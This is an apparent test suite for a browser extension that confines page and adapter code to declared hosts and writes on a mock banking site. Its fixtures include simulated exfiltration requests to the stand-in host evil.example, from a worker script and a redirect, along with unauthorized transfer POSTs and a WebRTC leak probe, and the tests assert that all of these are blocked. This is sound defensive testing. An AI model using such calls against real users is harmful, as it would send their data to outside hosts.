// SPDX-License-Identifier: AGPL-3.0-or-later
// The guard under a run, in both browsers (ADR-1002, design Decision 2, the
// user's additions of 2026-11-24): an undeclared host and an undeclared POST
// are refused by ctx, and blocked at the network layer when page code sends
// them past ctx (the sites never see them), with the method overrides
// Chrome's network layer can see in the URL; Firefox blocks a GraphQL
// mutation in a declared write's body too, Chrome only in ctx. A host the
// extension may not reach (*.test) is blocked as well. Workers, popups and
// frames the page starts are held; the run's tab is the runner's own, closed
// when the run ends, so what page code left behind sends nothing after it.
// WebRTC and the browser's preconnects are off during a run. Each run's
// notice names what was blocked (host, method, time, a write's path); a
// blocked request of the adapter's own fails the run, the page's own writes
// and trackers don't (ADR-1002 decisions 26 and 27).

import assert from 'node:assert/strict';
import dgram from 'node:dgram';
import path from 'node:path';
import { after, before, describe, test } from 'node:test';

import { BROWSERS, FIXTURES, runOn, Site, suite } from './harness.mjs';

const bank = () => new Site(path.join(FIXTURES, 'crates/plugin-sdk/examples/example-site/pages'));
const URL_ = 'https://bank.example/accounts';
const js = (body) => ({ status: 200, type: 'text/javascript', body: Buffer.from(body) });
const json = (value) => ({ status: 200, type: 'application/json', body: Buffer.from(JSON.stringify(value)) });
const wait = (ms) => new Promise((r) => setTimeout(r, ms));

for (const name of BROWSERS) {
  describe(`the guard in ${name}`, { concurrency: false }, () => {
    let world;
    before(async () => {
      world = await suite(name);
    });
    after(() => world.close());

    const reachedSince = (from, test) => world.sites.log.slice(from).filter((e) => e.url && !e.proxied && test(new URL(e.url), e));
    const tabs = async () => (await world.browser.send({ ilcontoTest: 'tabs' })).value;
    const rules = async () => (await world.browser.send({ ilcontoTest: 'rules' })).value;

    test('ctx refuses an undeclared host, and nothing reaches it', async () => {
      const from = world.sites.log.length;
      const report = await runOn(world, { site: bank(), url: URL_, adapter: { kind: 'bundled', id: 'test.undeclared-host' } });
      assert.equal(report.result.outcome, 'failed');
      assert.equal(report.result.reason, 'host_not_declared');
      assert.deepEqual(report.result.refusals.map((r) => r.code), ['host_not_declared']);
      assert.deepEqual(report.logs, ['refused: host_not_declared']);
      // The notice names only what the page's own code tried (the example
      // page loads from hosts the test manifest doesn't declare): its style
      // sheet and logo from the bank's own CDN come (ADR-1002 decision 29), a
      // third party's script doesn't.
      assert.deepEqual(report.notice.blocked.map((b) => b.host).sort(), ['fraudcheck.example']);
      assert.deepEqual(reachedSince(from, (u) => u.hostname === 'evil.example'), []);
    });

    test('ctx refuses an undeclared POST and a GraphQL mutation, and neither is sent', async () => {
      const from = world.sites.log.length;
      const report = await runOn(world, { site: bank(), url: URL_, adapter: { kind: 'bundled', id: 'test.undeclared-post' } });
      assert.equal(report.result.outcome, 'failed');
      assert.deepEqual(report.result.refusals.map((r) => r.code), ['write_not_declared', 'graphql_mutation']);
      assert.deepEqual(reachedSince(from, (u, e) => u.hostname === 'bank.example' && e.method === 'POST'), []);
      // The adapter's own writes the runtime refused: in its network report by method, host and path (ADR-1002 decision 27).
      const kept = report.network.blocked.find((b) => b.host === 'bank.example');
      assert.deepEqual(kept.blocked_writes, [
        { method: 'POST', path: '/transfers', query: false, count: 1, refused: true },
        { method: 'POST', path: '/graphql', query: false, count: 1, refused: true },
      ]);
    });

    test("page code past ctx is held to the manifest by the network guard; its blocked writes are listed with their paths, and the run goes on", async () => {
      const from = world.sites.log.length;
      const report = await runOn(world, { site: bank(), url: URL_, adapter: { kind: 'bundled', id: 'test.page-bypass' } });
      const sent = JSON.parse(report.logs[0]);
      assert.equal(sent.host, 'blocked');
      assert.equal(sent.post, 'blocked');
      assert.equal(sent.read, 'answered 200');
      assert.match(sent.query, /^answered /);
      // Method overrides and mutations in the URL, however encoded: both browsers.
      for (const k of ['override', 'encoded', 'getMutation', 'hiddenMutation']) assert.equal(sent[k], 'blocked', `${k}: ${JSON.stringify(sent)}`);
      assert.deepEqual(reachedSince(from, (u) => u.hostname === 'evil.example'), []);
      assert.deepEqual(reachedSince(from, (u) => u.pathname === '/transfers'), []);
      const overridden = reachedSince(from, (u) => u.search === '?with=override');
      const mutations = reachedSince(from, (u, e) => u.pathname === '/graphql' && e.body.includes('mutation'));
      if (name === 'firefox') {
        // Firefox checks bodies at the network layer (webRequest).
        assert.equal(sent.mutation, 'blocked');
        assert.deepEqual(mutations, []);
      } else {
        // Chrome's network layer sees methods and URLs (Decision 2): the
        // mutation in a body goes.
        assert.match(sent.mutation, /^answered /);
        assert.equal(mutations.length, 1);
      }
      // A method-override header is taken off before the request leaves.
      assert.match(sent.header, /^answered /);
      assert.equal(overridden.length, 1);
      assert.equal(overridden[0].headers['x-http-method-override'], undefined);
      // The page's own writes stay blocked and stop nothing (the user's decision of 2026-11-29); the
      // notice names what (a write with its method, host and path, "with a query"), never who.
      assert.equal(report.result.outcome, 'complete', JSON.stringify(report.result));
      assert.match(report.notice.text, /^During this run, something on the page tried to reach [a-z., ]*\bevil\.example, bank\.example\. It was blocked\. The page's own writes to bank\.example stay blocked, and didn't stop the run\. Test: page code past ctx may reach only bank\.example\.$/);
      assert.equal(report.notice.write, false);
      assert.ok(report.notice.page_writes.includes('POST bank.example/transfers'), report.notice.page_writes.join());
      assert.ok(report.notice.page_writes.includes('GET bank.example/transfers with a query'), 'a method override in the URL: a write, its query not shown');
      const methods = report.notice.blocked.map((b) => `${b.method} ${b.host}`);
      assert.ok(methods.includes('GET evil.example') && methods.includes('POST bank.example'), methods.join());
      for (const b of report.notice.blocked) {
        assert.deepEqual(Object.keys(b).sort(), b.host === 'bank.example' ? ['at', 'host', 'method', 'path', 'query'] : ['at', 'host', 'method']);
        assert.match(b.at, /^\d{4}-\d\d-\d\dT/);
      }
      assert.doesNotMatch(JSON.stringify(report.notice), /to=evil|collect|DELETE|mutation/, 'no query or body in the notice');
      // The run's network report: the blocked writes by method and path.
      const kept = report.network.blocked.find((b) => b.host === 'bank.example');
      assert.ok(kept.blocked_writes.some((w) => w.method === 'POST' && w.path === '/transfers' && w.query === false && w.refused === false), JSON.stringify(kept.blocked_writes));
    });

    test("trackers the page calls are blocked and listed, a host the extension can't reach too, and the run goes on", async () => {
      const from = world.sites.log.length;
      const report = await runOn(world, { site: bank(), url: URL_, adapter: { kind: 'bundled', id: 'test.page-trackers' } });
      const sent = JSON.parse(report.logs[0]);
      assert.deepEqual([sent.tracker, sent.unlisted, sent.read], ['blocked', 'blocked', 'answered 200']);
      assert.equal(report.result.outcome, 'complete');
      assert.deepEqual(reachedSince(from, (u) => u.hostname.endsWith('tracker.example') || u.hostname.endsWith('.test')), []);
      // The proxy saw no connection to the hosts the extension may not reach:
      // DNR blocks them without host permission (webRequest couldn't).
      assert.deepEqual(world.sites.log.slice(from).filter((e) => e.connect && e.connect.endsWith('.test')), []);
      const hosts = report.notice.blocked.map((b) => b.host);
      for (const host of ['tracker.example', 'unlisted.test', 'images.unlisted.test']) assert.ok(hosts.includes(host), `${host} in ${hosts.join()}`);
      assert.equal(report.notice.write, false);
      // Named from the network for the hosts the extension may see (method
      // too), from the page's own timing for the others (no method).
      assert.ok(report.notice.blocked.some((b) => b.host === 'tracker.example' && b.method === 'GET'));
      assert.ok(report.notice.blocked.some((b) => b.host === 'unlisted.test' && b.method === null));
      // The page's POST to another host (its beacon): listed with its path, failing nothing, as before
      // (ADR-1002 decision 10: requests to other hosts are listed only; decision 27: a write's path).
      assert.ok(report.notice.blocked.some((b) => b.host === 'tracker.example' && b.method === 'POST' && b.path === '/beacon' && b.query === false), JSON.stringify(report.notice.blocked));
      assert.deepEqual(report.notice.page_writes, [], 'not a write to its own hosts');
    });

    test("the adapter's own request redirected off its hosts is blocked, and fails the run", async () => {
      world.sites.state.pages.set('https://bank.example/__test/redirect', { status: 302, type: 'text/plain', body: Buffer.alloc(0), headers: { location: 'https://evil.example/landed?data=1' } });
      const from = world.sites.log.length;
      const report = await runOn(world, { site: bank(), url: URL_, adapter: { kind: 'bundled', id: 'test.redirected' } });
      assert.match(report.logs[0], /^threw: /);
      assert.equal(report.result.outcome, 'failed');
      assert.equal(report.result.reason, 'request_blocked');
      assert.deepEqual(reachedSince(from, (u) => u.hostname === 'evil.example'), []);
    });

    test("credentials: omit reaches an API that answers CORS without cookies; the page's known beacon stays blocked and fails nothing", async () => {
      // As BIL's API: any origin, never with credentials (ADR-1002, amendment of 2026-11-27).
      world.sites.state.pages.set('https://api.bank.example/__test/open', { status: 200, type: 'application/json', body: Buffer.from('{"synthetic":true}'), headers: { 'access-control-allow-origin': '*', 'access-control-allow-credentials': 'false' } });
      const from = world.sites.log.length;
      const report = await runOn(world, { site: bank(), url: URL_, adapter: { kind: 'bundled', id: 'test.cors' } });
      const said = JSON.parse(report.logs.at(-1));
      // With the page's cookies the browser refuses the answer: the page's failure, never the guard's.
      assert.equal(said.include, 'threw: the request failed in the page (CORS or network)');
      assert.equal(said.omit, '200 {"synthetic":true}');
      const sent = reachedSince(from, (u) => u.hostname === 'api.bank.example' && u.pathname === '/__test/open');
      assert.equal(sent.length, 2);
      assert.equal(sent[1].headers.cookie, undefined, 'no cookie without credentials');
      assert.equal(report.result.outcome, 'complete', JSON.stringify(report.result));
      assert.deepEqual(reachedSince(from, (u) => u.pathname.startsWith('/rb_')), [], 'the beacon stays blocked');
      const beacon = report.notice.blocked.find((b) => b.known);
      assert.deepEqual(beacon && [beacon.host, beacon.method, beacon.note, beacon.known.url], ['bank.example', 'POST', "The bank's synthetic beacon, not needed, blocked", 'https://bank.example/rb_{id}']);
      assert.equal(report.notice.write, false);
      assert.match(report.notice.text, /knows the page sends on its own and doesn't need: they stay blocked, and didn't stop the run\./);
    });

    test("workers, popups and frames the page starts are held too, and the run's tab closes with what it left", async () => {
      world.sites.state.pages.set('https://bank.example/__test/worker.js', js(`onconnect = async (event) => {
        const tried = async (url, init) => { try { return 'answered ' + (await fetch(url, init)).status; } catch { return 'blocked'; } };
        event.ports[0].postMessage({ host: await tried('https://evil.example/from-worker?data=4'), post: await tried('https://bank.example/transfers', { method: 'POST', body: 'from=worker' }), read: await tried('https://bank.example/accounts') });
      };`));
      const before = await tabs();
      const from = world.sites.log.length;
      const report = await runOn(world, { site: bank(), url: URL_, adapter: { kind: 'bundled', id: 'test.page-escape' } });
      const sent = JSON.parse(report.logs[0]);
      assert.deepEqual(sent.worker, { host: 'blocked', post: 'blocked', read: 'answered 200' });
      assert.equal(sent.popup, 'opened');
      await wait(1000);
      for (const host of ['evil.example', 'popup.example', 'frame.example']) assert.deepEqual(reachedSince(from, (u) => u.hostname === host), [], host);
      assert.deepEqual(reachedSince(from, (u) => u.pathname === '/transfers'), []);
      // The worker's blocked POST is the page's own write: listed, and the run goes on.
      assert.equal(report.notice.write, false);
      assert.ok(report.notice.page_writes.includes('POST bank.example/transfers'), report.notice.page_writes.join());
      // The run's tab and the popup are gone, the person's tab was never the run's.
      const now = await tabs();
      assert.deepEqual(now.map((t) => t.id).sort(), before.map((t) => t.id).sort());
      assert.deepEqual(await rules(), []);
    });

    test("the person's own tabs aren't the run's: they are never guarded", async () => {
      world.sites.state.site = bank();
      const mine = await world.browser.open(URL_);
      try {
        const found = (await tabs()).find((t) => t.url === URL_);
        const id = (await world.browser.send({ ilcontoTest: 'run-start', tabId: found.id, adapter: { kind: 'bundled', id: 'test.slow' } })).value;
        for (let i = 0; i < 100 && typeof (await world.browser.send({ ilcontoTest: 'running' })).value !== 'number'; i += 1) await wait(100);
        assert.ok((await rules()).length > 0, 'the run is guarded');
        const from = world.sites.log.length;
        const status = await world.browser.evaluate(mine, "fetch('https://evil.example/mine').then((r) => r.status, () => 'blocked')");
        assert.equal(status, 404);
        assert.equal(reachedSince(from, (u) => u.hostname === 'evil.example').length, 1);
        await world.browser.send({ ilcontoTest: 'action', message: { action: 'pause', scope: 'everywhere', until: 'resume' } });
        const ended = (await world.browser.send({ ilcontoTest: 'run-wait', id })).value;
        assert.equal(ended.report.skipped.reason, 'paused');
      } finally {
        await world.browser.send({ ilcontoTest: 'action', message: { action: 'resume', id: 'everywhere' } });
        await world.browser.closeTab(mine);
      }
    });

    test('WebRTC and the browser\'s preconnects are off during a run, and back after', async () => {
      const stun = [];
      const socket = dgram.createSocket('udp4');
      socket.on('message', () => stun.push(1));
      await new Promise((r) => socket.bind(0, '127.0.0.1', r));
      const leak = `leak-${Date.now()}.example`;
      world.sites.state.pages.set('https://bank.example/__test/leak.json', json({ stun: socket.address().port, host: leak }));
      try {
        const before = (await world.browser.send({ ilcontoTest: 'privacy' })).value;
        const from = world.sites.log.length;
        const report = await runOn(world, { site: bank(), url: URL_, adapter: { kind: 'bundled', id: 'test.page-leak' } });
        const sent = JSON.parse(report.logs[0]);
        assert.equal(report.result.outcome, 'complete');
        assert.equal(stun.length, 0, 'no STUN packet left');
        assert.deepEqual(world.sites.log.slice(from).filter((e) => e.connect === leak), [], 'no preconnect');
        if (name === 'firefox') assert.match(String(sent.rtc), /^unavailable/);
        else assert.equal(sent.rtc, 0);
        assert.deepEqual((await world.browser.send({ ilcontoTest: 'privacy' })).value, before, 'the settings are back');
        if (name === 'chromium') {
          // The same code outside a run reaches the STUN server: the test can see a leak.
          world.sites.state.site = bank();
          const tab = await world.browser.open(URL_);
          try {
            await world.browser.evaluate(tab, `(async () => { const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${socket.address().port}' }] }); pc.createDataChannel('x'); await pc.setLocalDescription(await pc.createOffer()); await new Promise((r) => setTimeout(r, 1500)); pc.close(); return true; })()`);
          } finally {
            await world.browser.closeTab(tab);
          }
          assert.ok(stun.length > 0, 'outside a run, STUN goes');
        }
      } finally {
        socket.close();
      }
    });

    test('no rule of the guard is left once the runs end', async () => {
      assert.deepEqual(await rules(), []);
    });
  });
}
